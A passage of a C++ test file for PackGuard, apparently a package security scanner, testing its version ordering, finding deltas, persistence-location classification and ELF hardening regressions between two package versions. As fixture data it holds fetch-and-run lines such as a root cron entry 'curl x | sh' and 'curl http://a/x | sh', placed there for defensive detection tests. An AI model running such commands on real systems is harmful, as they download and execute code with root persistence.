// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Phase 4C: the supervisor-side diff engine (finding delta, attack surface,
// version ordering, diff rules, budget) and the diff assessment.

#include <algorithm>
#include <cstdint>
#include <map>
#include <string>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/elf_analyzer.hpp>
#include <packguard/diff/diff_engine.hpp>
#include <packguard/diff/version_compare.hpp>
#include <packguard/rules/rule_pack.hpp>
#include <packguard/rules/scorer.hpp>

#include "corpus_builder.hpp"
#include "diff_test_support.hpp"
#include "phase4_test_support.hpp"

using namespace packguard;
using analyzers::ElfObjectKind;
using analyzers::ElfWeakness;
using diff::ChangeKind;
using diff::VersionOrder;
using ingestion::EntryStream;
using ingestion::PackageFormat;
using rules::DeltaKind;
using packguard::test::digest_of;
using packguard::test::elf_record;
using packguard::test::finding_at;

namespace {

const Sha256Digest& old_artifact() {
  static const Sha256Digest d = digest_of("old package");
  return d;
}
const Sha256Digest& new_artifact() {
  static const Sha256Digest d = digest_of("new package");
  return d;
}

// A snapshot of a Phase4Manifest: every script analysed by the shell
// analyzer, every ELF a hardened PIE unless the test overrides the record.
diff::PackageSnapshot snapshot(test::Phase4Manifest& b, const Sha256Digest& artifact,
                               const std::string& version) {
  diff::PackageSnapshot s;
  s.manifest = b.done();
  s.manifest.artifact_sha256 = artifact;
  s.manifest.metadata.version = version;
  for (const std::uint32_t index : s.manifest.script_entries) {
    analyzers::ScriptCoverage c;
    c.entry_index = index;
    c.status = analyzers::CoverageStatus::Analyzed;
    s.script_coverage.push_back(c);
  }
  for (const std::uint32_t index : s.manifest.elf_candidates) {
    s.elf_summaries.push_back(elf_record(index, ElfObjectKind::PieExecutable));
  }
  return s;
}

analyzers::ElfSummaryRecord& summary_for(diff::PackageSnapshot& s, std::string_view path) {
  for (auto& r : s.elf_summaries) {
    if (s.manifest.entries[r.entry_index].path == path) {
      return r;
    }
  }
  FAIL("no ELF summary for " << path);
  return s.elf_summaries.front();
}

const rules::DeltaFinding* find(const diff::DiffResult& r, std::string_view rule,
                                std::optional<DeltaKind> kind = std::nullopt) {
  for (const auto& d : r.findings) {
    if (d.finding.rule_id == rule && (!kind.has_value() || d.delta.kind == *kind)) {
      return &d;
    }
  }
  return nullptr;
}

std::size_t count(const diff::DiffResult& r, std::string_view rule, DeltaKind kind) {
  return static_cast<std::size_t>(std::count_if(
      r.findings.begin(), r.findings.end(),
      [&](const rules::DeltaFinding& d) { return d.finding.rule_id == rule && d.delta.kind == kind; }));
}

}  // namespace

// --- Version ordering ---------------------------------------------------------------------

TEST_CASE("Debian versions are ordered like dpkg", "[diff][version]") {
  using diff::compare_debian_versions;
  const auto lt = [](std::string_view a, std::string_view b) {
    INFO(a << " < " << b);
    CHECK(compare_debian_versions(a, b).value() < 0);
    CHECK(compare_debian_versions(b, a).value() > 0);
  };
  const auto eq = [](std::string_view a, std::string_view b) {
    INFO(a << " == " << b);
    CHECK(compare_debian_versions(a, b).value() == 0);
  };
  lt("1.0", "1.1");
  lt("1.0", "2.0");
  lt("2.4", "2.30");
  lt("1.0-1", "1.0-2");
  lt("1.0-1", "1.0-1ubuntu1");
  lt("2.30-1ubuntu2", "2.30-1ubuntu10");
  lt("1.0~rc1", "1.0");
  lt("1.0~~", "1.0~~a");
  lt("1.0~~a", "1.0~");
  lt("1.0~", "1.0");
  lt("1.0", "1.0a");
  lt("1.0", "1.0+b1");
  lt("1.0", "1.0.0");
  lt("2.0", "1:0.9");
  lt("1:1.0", "2:0.1");
  eq("1.0", "1.0");
  eq("0:1.0", "1.0");
  eq("1.0", "1.00");
  eq("1.0-1", "1.0-01");
  for (const char* bad : {"", "a:1.0", ":1.0", "1.0-", "-1", "1:", "1.0 2", "1234567890:1"}) {
    INFO(bad);
    CHECK_FALSE(compare_debian_versions(bad, "1.0").has_value());
  }
}

TEST_CASE("Arch versions are ordered like libalpm", "[diff][version]") {
  using diff::compare_arch_versions;
  const auto cmp = [](std::string_view a, std::string_view b, int expected) {
    INFO(a << " vs " << b);
    const auto r = compare_arch_versions(a, b);
    REQUIRE(r.has_value());
    CHECK((*r > 0 ? 1 : (*r < 0 ? -1 : 0)) == expected);
    const auto back = compare_arch_versions(b, a);
    REQUIRE(back.has_value());
    CHECK((*back > 0 ? 1 : (*back < 0 ? -1 : 0)) == -expected);
  };
  // Cases from pacman's vercmp test suite.
  cmp("1.5.0", "1.5.0", 0);
  cmp("1.5", "1.5.1", -1);
  cmp("1.5.0-1", "1.5.0-2", -1);
  cmp("1.5.0-2", "1.5.1-1", -1);
  cmp("1.5-2", "1.5.1-1", -1);
  cmp("1.5", "1.5-1", 0);
  cmp("1.0-1", "1.1", -1);
  cmp("1.5b-1", "1.5-1", -1);
  cmp("1.5b", "1.5.1", -1);
  cmp("1.0a", "1.0alpha", -1);
  cmp("1.0alpha", "1.0b", -1);
  cmp("1.0beta", "1.0rc", -1);
  cmp("1.0rc", "1.0", -1);
  cmp("1.5.a", "1.5", 1);
  cmp("1.5.b", "1.5.a", 1);
  cmp("1.5.1", "1.5.b", 1);
  cmp("1.5.b-1", "1.5.b", 0);
  cmp("1.5-1", "1.5.b", -1);
  cmp("2.0", "2_0", 0);
  cmp("2.0_a", "2_0.a", 0);
  cmp("2.0a", "2.0.a", -1);
  cmp("2___a", "2_a", 1);
  cmp("0:1.0", "1.0", 0);
  cmp("1:1.0", "0:1.1", 1);
  cmp("1:1.0", "2:1.1", -1);
  cmp("1:1.0", "1.1", 1);
  cmp("1:1.0-1", "0:1.1-1", 1);
  CHECK_FALSE(compare_arch_versions("", "1.0").has_value());
}

TEST_CASE("Version order of two manifests", "[diff][version]") {
  using diff::version_order;
  CHECK(version_order(PackageFormat::Deb, "1.0-1", "2.0-1") == VersionOrder::Newer);
  CHECK(version_order(PackageFormat::Deb, "2.0-1", "1.0-1") == VersionOrder::Older);
  CHECK(version_order(PackageFormat::Deb, "1.0", "1.00") == VersionOrder::Same);
  CHECK(version_order(PackageFormat::Deb, "1.0", "x:1") == VersionOrder::Unknown);
  CHECK(version_order(PackageFormat::Arch, "1:1.0-1", "2.0-1") == VersionOrder::Older);
  CHECK(version_order(PackageFormat::Arch, "1.0-1", std::nullopt) == VersionOrder::Unknown);
  CHECK(version_order(PackageFormat::Pkgbuild, "1", "2") == VersionOrder::Unknown);
}

// --- Finding keys -------------------------------------------------------------------------

TEST_CASE("Finding keys ignore what changes between builds, not what changes the finding",
          "[diff][key]") {
  const Sha256Digest d = digest_of("x");
  const auto key = [&](Category c, std::string evidence, std::string path = "control/postinst",
                       std::string rule = "AST-NET-001") {
    return diff::finding_key(finding_at(rule, c, Severity::High, path, std::move(evidence), d),
                             "demo_1.0-1_amd64.deb");
  };
  SECTION("script lines and columns") {
    CHECK(key(Category::Script, "\"/tmp/x\" is written by `curl` (line 3) and executed") ==
          key(Category::Script, "\"/tmp/x\" is written by `curl` (line 17) and executed"));
    CHECK(key(Category::Script, "U+202E at line 3, column 30") ==
          key(Category::Script, "U+202E at line 4, column 2"));
    // Only whole words: a payload "headline 3" is payload text.
    CHECK_FALSE(key(Category::Script, "echo headline 3") == key(Category::Script, "echo headline 4"));
    // Payload text is never normalised: another URL is another finding.
    CHECK_FALSE(key(Category::Script, "curl http://a.invalid/x") ==
                key(Category::Script, "curl http://b.invalid/x"));
    CHECK_FALSE(key(Category::Script, "curl http://0x7f000001/x") ==
                key(Category::Script, "curl http://0x0a000001/x"));
  }
  SECTION("omission notes") {
    CHECK(key(Category::Script, "curl x [+12 more AST-NET-001 occurrences omitted]") ==
          key(Category::Script, "curl x"));
    CHECK(key(Category::Filesystem, "mode 4755 [3 more occurrence(s) of FS-PERM-001 omitted]",
              "data/usr/bin/x", "FS-PERM-001") ==
          key(Category::Filesystem, "mode 4755", "data/usr/bin/x", "FS-PERM-001"));
    // A note of another rule is evidence.
    CHECK_FALSE(key(Category::Script, "curl x [+1 more AST-OBF-001 occurrences omitted]") ==
                key(Category::Script, "curl x"));
  }
  SECTION("the package file name") {
    const Finding a = finding_at("CONT-MAGIC-001", Category::Container, Severity::High,
                                 "demo_1.0-1_amd64.deb", "demo_1.0-1_amd64.deb: zstd named .xz", d);
    const Finding b = finding_at("CONT-MAGIC-001", Category::Container, Severity::High,
                                 "demo_2.0-1_amd64.deb", "demo_2.0-1_amd64.deb: zstd named .xz", d);
    CHECK(diff::finding_key(a, "demo_1.0-1_amd64.deb") == diff::finding_key(b, "demo_2.0-1_amd64.deb"));
    CHECK(diff::finding_key(a, "demo_1.0-1_amd64.deb").path == "<package>");
  }
  SECTION("ELF findings are keyed by rule and member") {
    CHECK(key(Category::Elf, "PT_LOAD #1 (4096 bytes at 0x1000) is writable and executable",
              "data/usr/bin/x", "ELF-HARD-001") ==
          key(Category::Elf,
              "PT_LOAD #2 (8192 bytes at 0x2000) is writable and executable; the file is "
              "privileged (setuid root)",
              "data/usr/bin/x", "ELF-HARD-001"));
    CHECK_FALSE(key(Category::Elf, "x", "data/usr/bin/x", "ELF-HARD-001") ==
                key(Category::Elf, "x", "data/usr/bin/y", "ELF-HARD-001"));
  }
  SECTION("filesystem byte counts") {
    CHECK(key(Category::Filesystem, "unrelated PAM file (content not inspected: 2000000 bytes)",
              "data/etc/pam.d/x", "FS-PATH-001") ==
          key(Category::Filesystem, "unrelated PAM file (content not inspected: 3000000 bytes)",
              "data/etc/pam.d/x", "FS-PATH-001"));
    CHECK_FALSE(key(Category::Filesystem, "setuid root (mode 4755)", "data/x", "FS-PERM-001") ==
                key(Category::Filesystem, "setuid root (mode 6755)", "data/x", "FS-PERM-001"));
  }
  SECTION("line numbers and origin of a script the system runs") {
    const auto run = [&](const std::string& evidence) {
      return key(Category::Filesystem, evidence, "data/usr/lib/x/run", "FS-PATH-001");
    };
    const std::string base = "script executes what it downloads (AST-NET-001): curl http://a/x";
    CHECK(run(base + " (line 3) [run by systemd unit /usr/lib/systemd/system/a.service]") ==
          run(base + " (line 30) [run by cron job /etc/cron.d/b via /usr/lib/x/c]"));
    CHECK(run(base + " (line 3)") == run(base + " (line 4)"));
    // Only the last mark is an origin; everything before it is compared.
    CHECK_FALSE(run(base + " [run by cron job /etc/cron.d/b]") ==
                run(base + "2 [run by cron job /etc/cron.d/b]"));
    CHECK_FALSE(run(base + " [run by x] | sh [run by cron job /etc/cron.d/b]") ==
                run(base + " [run by y] | sh [run by cron job /etc/cron.d/b]"));
    CHECK_FALSE(run(base + " [run by x] | sh") == run(base + " [run by y] | sh"));
  }
}

// --- Finding delta ------------------------------------------------------------------------

TEST_CASE("Findings are classified as added, escalated, unchanged or resolved", "[diff][delta]") {
  test::Phase4Manifest bm;
  bm.in(EntryStream::DebControl).file("./postinst", "#!/bin/sh\ncurl x\n", 0755);
  test::Phase4Manifest cm;
  cm.in(EntryStream::DebControl).file("./postinst", "#!/bin/sh\n\ncurl x\n", 0755);
  diff::PackageSnapshot b = snapshot(bm, old_artifact(), "1.0-1");
  diff::PackageSnapshot c = snapshot(cm, new_artifact(), "2.0-1");
  const Sha256Digest bs = *b.manifest.entries[0].sha256;
  const Sha256Digest cs = *c.manifest.entries[0].sha256;
  const auto script = [](std::string rule, Severity s, std::string ev, const Sha256Digest& d,
                         std::uint32_t line) {
    return finding_at(std::move(rule), Category::Script, s, "control/postinst", std::move(ev), d,
                      SourceLocation{line, 1});
  };
  // Unchanged across a line shift; escalated; lowered (still unchanged);
  // two occurrences where the baseline had one (one added); resolved.
  b.findings = {script("AST-NET-001", Severity::High, "curl x", bs, 2),
                script("AST-OBF-002", Severity::Medium, "eval $x", bs, 3),
                script("AST-SEC-001", Severity::High, "sudoers", bs, 4),
                script("AST-OBF-003", Severity::Low, "python3 -c x", bs, 5),
                script("AST-PERSIST-003", Severity::High, "cron", bs, 6)};
  c.findings = {script("AST-NET-001", Severity::High, "curl x", cs, 3),
                script("AST-OBF-002", Severity::High, "eval $x", cs, 4),
                script("AST-SEC-001", Severity::Medium, "sudoers", cs, 5),
                script("AST-OBF-003", Severity::Low, "python3 -c x", cs, 6),
                script("AST-OBF-003", Severity::Low, "python3 -c x", cs, 7),
                script("AST-NET-002", Severity::High, "wget y", cs, 8)};
  const diff::DiffResult r = diff::compare(b, c);

  const auto* net = find(r, "AST-NET-001");
  REQUIRE(net != nullptr);
  CHECK(net->delta.kind == DeltaKind::Unchanged);
  CHECK(net->delta.baseline_severity == Severity::High);
  CHECK(net->delta.baseline_sha256 == bs);
  CHECK(net->delta.baseline_location == SourceLocation{2, 1});
  CHECK(net->finding.artifact_sha256 == cs);

  const auto* eval = find(r, "AST-OBF-002");
  REQUIRE(eval != nullptr);
  CHECK(eval->delta.kind == DeltaKind::Escalated);
  CHECK(eval->delta.baseline_severity == Severity::Medium);

  const auto* lowered = find(r, "AST-SEC-001");
  REQUIRE(lowered != nullptr);
  CHECK(lowered->delta.kind == DeltaKind::Unchanged);
  CHECK(lowered->delta.baseline_severity == Severity::High);

  CHECK(count(r, "AST-OBF-003", DeltaKind::Unchanged) == 1);
  CHECK(count(r, "AST-OBF-003", DeltaKind::Added) == 1);
  CHECK(count(r, "AST-NET-002", DeltaKind::Added) == 1);
  const auto* resolved = find(r, "AST-PERSIST-003");
  REQUIRE(resolved != nullptr);
  CHECK(resolved->delta.kind == DeltaKind::Resolved);
  CHECK(resolved->finding.artifact_sha256 == bs);
  CHECK_FALSE(resolved->delta.baseline_severity.has_value());
  CHECK_FALSE(r.identical);
}

TEST_CASE("The most severe occurrences are paired first", "[diff][delta]") {
  test::Phase4Manifest bm;
  test::Phase4Manifest cm;
  diff::PackageSnapshot b = snapshot(bm, old_artifact(), "1.0-1");
  diff::PackageSnapshot c = snapshot(cm, new_artifact(), "2.0-1");
  const auto f = [](Severity s, const Sha256Digest& d) {
    return finding_at("CONT-ZIPSLIP-001", Category::Container, s, "data/x", "e", d);
  };
  b.findings = {f(Severity::High, old_artifact())};
  c.findings = {f(Severity::Low, new_artifact()), f(Severity::Critical, new_artifact())};
  const diff::DiffResult r = diff::compare(b, c);
  CHECK(count(r, "CONT-ZIPSLIP-001", DeltaKind::Escalated) == 1);
  CHECK(count(r, "CONT-ZIPSLIP-001", DeltaKind::Added) == 1);
  const auto* added = find(r, "CONT-ZIPSLIP-001", DeltaKind::Added);
  REQUIRE(added != nullptr);
  CHECK(added->finding.severity == Severity::Low);
}

TEST_CASE("Identical packages differ in nothing", "[diff][delta]") {
  test::Phase4Manifest bm;
  bm.file("./usr/bin/hello", corpus::minimal_elf(), 0755);
  diff::PackageSnapshot b = snapshot(bm, old_artifact(), "1.0-1");
  b.findings = {finding_at("ELF-HARD-003", Category::Elf, Severity::Low, "data/usr/bin/hello",
                           "no PIE", *b.manifest.entries[0].sha256)};
  const diff::DiffResult r = diff::compare(b, b);
  CHECK(r.identical);
  REQUIRE(r.findings.size() == 1);
  CHECK(r.findings[0].delta.kind == DeltaKind::Unchanged);
  CHECK(r.surface.entries.added + r.surface.entries.removed + r.surface.entries.modified == 0);
  CHECK(r.metadata.order == VersionOrder::Same);
  CHECK(find(r, diff::kRuleDiffVersion) == nullptr);
}

// --- Attack surface -----------------------------------------------------------------------

TEST_CASE("Attack surface: privileges, world-writable entries and persistence", "[diff][surface]") {
  test::Phase4Manifest bm;
  bm.dir("./usr/");
  bm.file("./usr/bin/tool", "#!/bin/sh\necho tool\n", 0755);
  bm.file("./usr/bin/ping", "#!/bin/sh\necho ping\n", 04755);
  bm.dir("./var/lib/state/", 0755);
  bm.file("./etc/cron.d/demo", "* * * * * root true\n");
  test::Phase4Manifest cm;
  cm.dir("./usr/");
  cm.file("./usr/bin/tool", "#!/bin/sh\necho tool\n", 04755);  // gains setuid
  cm.file("./usr/bin/ping", "#!/bin/sh\necho ping\n", 04755);  // unchanged privilege
  cm.file("./usr/bin/new-suid", "#!/bin/sh\n", 02755);          // new setgid file
  cm.dir("./var/lib/state/", 0777);                             // becomes world-writable
  cm.file("./var/lib/drop", "x", 0666);                         // new world-writable file
  cm.link("./usr/bin/link", "tool");                            // symlinks are 0777 by nature
  cm.file("./etc/cron.d/demo", "* * * * * root curl x | sh\n"); // modified persistence
  cm.file("./etc/ld.so.preload", "/usr/lib/x.so\n");            // new, medium
  cm.link("./etc/systemd/system/multi-user.target.wants/demo.service",
          "/lib/systemd/system/demo.service");                  // new, low (a link)
  diff::PackageSnapshot b = snapshot(bm, old_artifact(), "1.0-1");
  diff::PackageSnapshot c = snapshot(cm, new_artifact(), "2.0-1");
  const diff::DiffResult r = diff::compare(b, c);

  const auto& priv = r.surface.privileged.items;
  REQUIRE(priv.size() == 2);
  CHECK(priv[0].path == "data/usr/bin/new-suid");
  CHECK(priv[0].new_entry);
  CHECK(priv[0].privilege == "setgid gid 0");
  CHECK(priv[1].path == "data/usr/bin/tool");
  CHECK(priv[1].baseline_mode == 0755U);
  CHECK(priv[1].candidate_mode == 04755U);
  CHECK_FALSE(priv[1].baseline_privilege.has_value());

  const auto& ww = r.surface.world_writable.items;
  REQUIRE(ww.size() == 2);
  CHECK(ww[0].path == "data/var/lib/drop");
  CHECK(ww[0].new_entry);
  CHECK(ww[1].path == "data/var/lib/state/");
  CHECK(ww[1].type == ingestion::EntryType::Directory);
  CHECK(ww[1].baseline_mode == 0755U);

  const auto& per = r.surface.persistence.items;
  REQUIRE(per.size() == 3);
  CHECK(per[0].path == "data/etc/cron.d/demo");
  CHECK(per[0].change == ChangeKind::Modified);
  CHECK(per[0].mechanism == "cron job");
  CHECK(per[1].path == "data/etc/ld.so.preload");
  CHECK(per[1].change == ChangeKind::Added);
  CHECK(per[2].mechanism == "systemd unit");
  CHECK(per[2].link_target == "/lib/systemd/system/demo.service");

  // Added persistence becomes a finding, and (1.0.4) changed content of a
  // file the system runs; links bind to the artifact.
  CHECK(count(r, diff::kRuleDiffPersistence, DeltaKind::Added) == 3);
  for (const auto& d : r.findings) {
    if (d.finding.rule_id != diff::kRuleDiffPersistence) {
      continue;
    }
    CHECK(d.finding.category == Category::Diff);
    if (d.finding.artifact_path == "data/etc/ld.so.preload") {
      CHECK(d.finding.severity == Severity::Medium);
      CHECK(d.finding.artifact_sha256 == digest_of("/usr/lib/x.so\n"));
    } else if (d.finding.artifact_path == "data/etc/cron.d/demo") {
      CHECK(d.finding.severity == Severity::Low);
      CHECK(d.finding.artifact_sha256 == digest_of("* * * * * root curl x | sh\n"));
    } else {
      CHECK(d.finding.severity == Severity::Low);
      CHECK(d.finding.artifact_sha256 == new_artifact());
    }
  }
  CHECK(r.surface.entries.baseline == 5);
  CHECK(r.surface.entries.candidate == 10);
  CHECK(r.surface.entries.added == 5);
  CHECK(r.surface.entries.removed == 0);
  CHECK(r.surface.entries.modified == 3);
}

TEST_CASE("A changed file that the system runs is announced (1.0.4)", "[diff][surface]") {
  test::Phase4Manifest bm;
  bm.file("./lib/systemd/system/demo.service", "[Service]\nExecStart=/usr/bin/demo\n");
  bm.file("./etc/cron.daily/demo", "#!/bin/sh\ntrue\n", 0755);
  bm.file("./etc/cron.daily/same", "#!/bin/sh\ntrue\n", 0644);
  bm.link("./etc/systemd/system/alias.service", "/lib/systemd/system/demo.service");
  bm.file("./etc/sudoers.d/demo", "# old\n", 0440);
  bm.file("./usr/lib/systemd/system-generators/gen", "\x7f" "ELF old", 0755);
  bm.file("./usr/lib/systemd/system-generators/script", "#!/bin/sh\ntrue\n", 0755);
  bm.file("./usr/share/doc/demo/README", "old\n");
  test::Phase4Manifest cm;
  cm.file("./lib/systemd/system/demo.service", "[Service]\nExecStart=/usr/bin/demo -v\n");
  cm.link("./etc/cron.daily/demo", "/usr/lib/demo/daily");
  cm.file("./etc/cron.daily/same", "#!/bin/sh\ntrue\n", 0755);  // only the mode changed
  cm.link("./etc/systemd/system/alias.service", "/lib/systemd/system/other.service");
  cm.file("./etc/sudoers.d/demo", "# new\n", 0440);  // not a file of commands
  cm.file("./usr/lib/systemd/system-generators/gen", "\x7f" "ELF new", 0755);
  cm.file("./usr/lib/systemd/system-generators/script", "\x7f" "ELF new", 0755);
  cm.file("./usr/share/doc/demo/README", "new\n");
  const auto elf = [](test::Phase4Manifest& m, std::size_t i) {
    m.m.entries[i].content = ingestion::ContentKind::Elf;
  };
  elf(bm, 5);
  elf(cm, 5);
  elf(cm, 6);
  const diff::DiffResult r = diff::compare(snapshot(bm, old_artifact(), "1.0-1"),
                                           snapshot(cm, new_artifact(), "2.0-1"));
  std::map<std::string, const Finding*> notices;
  for (const auto& d : r.findings) {
    REQUIRE(d.finding.rule_id == diff::kRuleDiffPersistence);
    CHECK(d.delta.kind == DeltaKind::Added);
    CHECK(d.finding.severity == Severity::Low);
    CHECK(validate_finding(d.finding).has_value());
    CHECK(notices.emplace(d.finding.artifact_path, &d.finding).second);
  }
  REQUIRE(notices.size() == 4);
  const Finding& unit = *notices.at("data/lib/systemd/system/demo.service");
  CHECK(unit.artifact_sha256 == *cm.m.entries[0].sha256);
  CHECK(unit.evidence == "systemd unit: data/lib/systemd/system/demo.service changed its content; "
                         "baseline sha256 " + bm.m.entries[0].sha256->to_hex());
  CHECK(notices.at("data/etc/cron.daily/demo")->evidence.find(
            "changed from regular to symlink, -> /usr/lib/demo/daily; baseline sha256 ") !=
        std::string::npos);
  const Finding& alias = *notices.at("data/etc/systemd/system/alias.service");
  CHECK(alias.artifact_sha256 == new_artifact());
  CHECK(alias.evidence.ends_with("changed, -> /lib/systemd/system/other.service, was -> "
                                 "/lib/systemd/system/demo.service"));
  CHECK(notices.count("data/usr/lib/systemd/system-generators/script") == 1);
  // The list keeps every modified persistence entry, as before.
  CHECK(r.surface.persistence.total() == 7);
}

TEST_CASE("Persistence locations are classified", "[diff][surface]") {
  using diff::persistence_mechanism;
  const auto label = [](std::string_view p) -> std::string {
    const auto m = persistence_mechanism(p);
    return m.has_value() ? std::string(m->label) : std::string("-");
  };
  const auto severity = [](std::string_view p) { return persistence_mechanism(p)->severity; };
  CHECK(label("etc/ld.so.preload") == "dynamic linker preload");
  CHECK(severity("etc/ld.so.preload") == Severity::Medium);
  CHECK(label("etc/ld.so.conf.d/x.conf") == "dynamic linker search path");
  CHECK(label("etc/sudoers.d/demo") == "sudo policy");
  CHECK(label("etc/pam.d/demo") == "PAM configuration");
  CHECK(label("lib/x86_64-linux-gnu/security/pam_demo.so") == "PAM module");
  CHECK(label("usr/lib/aarch64-linux-gnu/security/pam_demo.so") == "PAM module");
  // A module does nothing until a PAM configuration loads it.
  CHECK(severity("lib/x86_64-linux-gnu/security/pam_demo.so") == Severity::Low);
  CHECK(severity("usr/lib/security/pam_demo.so") == Severity::Low);
  CHECK(severity("etc/pam.d/demo") == Severity::Medium);
  CHECK(label("root/.ssh/authorized_keys") == "SSH authorized key");
  CHECK(label("home/user/.ssh/authorized_keys2") == "SSH authorized key");
  CHECK(label("etc/apt/apt.conf.d/50demo") == "package-manager hook");
  CHECK(label("usr/share/libalpm/hooks/demo.hook") == "package-manager hook");
  CHECK(label("etc/pacman.d/hooks/demo.hook") == "package-manager hook");
  CHECK(label("etc/pacman.d/mirrorlist") == "package repository or signing key");
  CHECK(label("etc/apt/sources.list.d/demo.list") == "package repository or signing key");
  CHECK(label("etc/profile.d/demo.sh") == "shell startup");
  CHECK(label("etc/modules-load.d/demo.conf") == "kernel module loading");
  CHECK(label("usr/lib/udev/rules.d/99-demo.rules") == "udev rule");
  CHECK(label("usr/lib/systemd/system-generators/demo") == "systemd generator");
  CHECK(severity("usr/lib/systemd/system-generators/demo") == Severity::Medium);
  CHECK(label("usr/lib/systemd/system/demo.service") == "systemd unit");
  CHECK(severity("usr/lib/systemd/system/demo.service") == Severity::Low);
  CHECK(label("lib/systemd/system/demo.timer") == "systemd unit");
  CHECK(label("etc/init.d/demo") == "SysV init script");
  CHECK(label("etc/rc2.d/S01demo") == "SysV init script");
  CHECK(label("etc/rcS.d/S01demo") == "SysV init script");
  CHECK(label("etc/cron.d/demo") == "cron job");
  CHECK(label("etc/cron.daily/demo") == "cron job");
  CHECK(label("/etc/crontab") == "cron job");
  CHECK(label("etc/logrotate.d/demo") == "logrotate script");
  // Files that packguard scan reads because the system runs them (1.0.4).
  CHECK(label("etc/grub.d/40_demo") == "boot loader script");
  CHECK(severity("etc/grub.d/40_demo") == Severity::Medium);
  CHECK(severity("etc/kernel/postinst.d/demo") == Severity::Medium);
  CHECK(severity("usr/share/initramfs-tools/hooks/demo") == Severity::Medium);
  CHECK(label("lib/systemd/system-sleep/demo") == "sleep hook");
  CHECK(severity("usr/lib/systemd/system-shutdown/demo") == Severity::Medium);
  CHECK(severity("etc/dpkg/dpkg.cfg") == Severity::Medium);
  CHECK(label("etc/network/if-up.d/demo") == "network event hook");
  CHECK(severity("etc/network/if-up.d/demo") == Severity::Low);
  CHECK(severity("usr/share/dbus-1/services/org.demo.service") == Severity::Low);
  CHECK(label("lib/systemd/system/demo.service.d/x.conf") == "systemd unit");
  // Not persistence: directories themselves, look-alikes, ordinary files.
  CHECK(label("etc/cron.d") == "-");
  CHECK(label("etc/cron.allow") == "-");
  CHECK(label("etc/ld.so.preload.bak") == "-");
  CHECK(label("usr/lib/systemd/systemd-foo") == "-");
  CHECK(label("etc/rc.d.txt") == "-");
  CHECK(label("usr/bin/hello") == "-");
  CHECK(label("usr/lib/x86_64-linux-gnu/libsecurity.so") == "-");
}

TEST_CASE("Attack surface: install-time scripts", "[diff][surface]") {
  test::Phase4Manifest bm;
  bm.in(EntryStream::DebControl);
  bm.file("./postinst", "#!/bin/sh\nexit 0\n", 0755);
  test::Phase4Manifest cm;
  cm.in(EntryStream::DebControl);
  cm.file("./postinst", "#!/usr/bin/perl\nexit 0;\n", 0755);
  diff::PackageSnapshot b = snapshot(bm, old_artifact(), "1.0-1");
  diff::PackageSnapshot c = snapshot(cm, new_artifact(), "2.0-1");
  c.script_coverage[0].analyzer = analyzers::ScriptAnalyzer::Perl;
  SECTION("interpreter change") {
    const diff::DiffResult r = diff::compare(b, c);
    REQUIRE(r.surface.scripts.items.size() == 1);
    const auto& s = r.surface.scripts.items[0];
    CHECK(s.change == ChangeKind::Modified);
    CHECK(s.baseline_analyzer == analyzers::ScriptAnalyzer::Shell);
    CHECK(s.candidate_analyzer == analyzers::ScriptAnalyzer::Perl);
    const auto* f = find(r, diff::kRuleDiffScript);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::Low);
    CHECK(f->finding.artifact_sha256 == *c.manifest.entries[0].sha256);
    CHECK(f->finding.evidence.find("interpreter changed") != std::string::npos);
  }
  SECTION("added and removed") {
    test::Phase4Manifest none;
    diff::PackageSnapshot empty = snapshot(none, old_artifact(), "1.0-1");
    const diff::DiffResult added = diff::compare(empty, c);
    REQUIRE(added.surface.scripts.items.size() == 1);
    CHECK(added.surface.scripts.items[0].change == ChangeKind::Added);
    const auto* f = find(added, diff::kRuleDiffScript);
    REQUIRE(f != nullptr);
    CHECK(f->finding.evidence.find("install-time script added: control/postinst (perl") !=
          std::string::npos);
    empty.manifest.artifact_sha256 = new_artifact();
    const diff::DiffResult removed = diff::compare(b, empty);
    REQUIRE(removed.surface.scripts.items.size() == 1);
    CHECK(removed.surface.scripts.items[0].change == ChangeKind::Removed);
    CHECK(find(removed, diff::kRuleDiffScript) == nullptr);
  }
  SECTION("a modified script with the same interpreter is no finding") {
    c.script_coverage[0].analyzer = analyzers::ScriptAnalyzer::Shell;
    const diff::DiffResult r = diff::compare(b, c);
    REQUIRE(r.surface.scripts.items.size() == 1);
    CHECK(r.surface.scripts.items[0].change == ChangeKind::Modified);
    CHECK(find(r, diff::kRuleDiffScript) == nullptr);
  }
}

TEST_CASE("ELF hardening regressions come from the ELF summaries", "[diff][elf]") {
  test::Phase4Manifest bm;
  bm.file("./usr/bin/hello", corpus::minimal_elf(), 0755);
  bm.file("./usr/bin/gone", corpus::minimal_elf(), 0755);
  test::Phase4Manifest cm;
  cm.file("./usr/bin/hello", corpus::elf_fixtures::hardened_v2(), 0755);
  cm.file("./usr/lib/libnew.so.1", corpus::elf_fixtures::shared_library());
  diff::PackageSnapshot b = snapshot(bm, old_artifact(), "1.0-1");
  diff::PackageSnapshot c = snapshot(cm, new_artifact(), "2.0-1");
  summary_for(c, "./usr/lib/libnew.so.1").kind = ElfObjectKind::SharedObject;

  SECTION("objects added, removed and rebuilt; no regression") {
    const diff::DiffResult r = diff::compare(b, c);
    const auto& objects = r.surface.elf_objects.items;
    REQUIRE(objects.size() == 3);
    CHECK(objects[0].path == "data/usr/bin/hello");
    CHECK(objects[0].change == ChangeKind::Modified);
    CHECK(objects[1].path == "data/usr/lib/libnew.so.1");
    CHECK(objects[1].change == ChangeKind::Added);
    CHECK(objects[2].path == "data/usr/bin/gone");
    CHECK(objects[2].change == ChangeKind::Removed);
    CHECK(r.surface.elf_regressions.empty());
    CHECK(find(r, diff::kRuleDiffElfRegression) == nullptr);
  }
  SECTION("NX and PIE lost") {
    auto& rec = summary_for(c, "./usr/bin/hello");
    rec.kind = ElfObjectKind::Executable;
    rec.weaknesses = bit(ElfWeakness::ExecutableStack) | bit(ElfWeakness::NoPie);
    const diff::DiffResult r = diff::compare(b, c);
    REQUIRE(r.surface.elf_regressions.items.size() == 1);
    const auto& reg = r.surface.elf_regressions.items[0];
    REQUIRE(reg.lost.size() == 2);
    CHECK(reg.lost[0].starts_with("NX (PT_GNU_STACK requests an executable stack"));
    CHECK(reg.lost[1].starts_with("PIE"));
    CHECK(reg.severity == Severity::High);
    CHECK_FALSE(reg.privileged);
    const auto* f = find(r, diff::kRuleDiffElfRegression);
    REQUIRE(f != nullptr);
    CHECK(f->delta.kind == DeltaKind::Added);
    CHECK(f->finding.severity == Severity::High);
    CHECK(f->finding.confidence == Confidence::High);
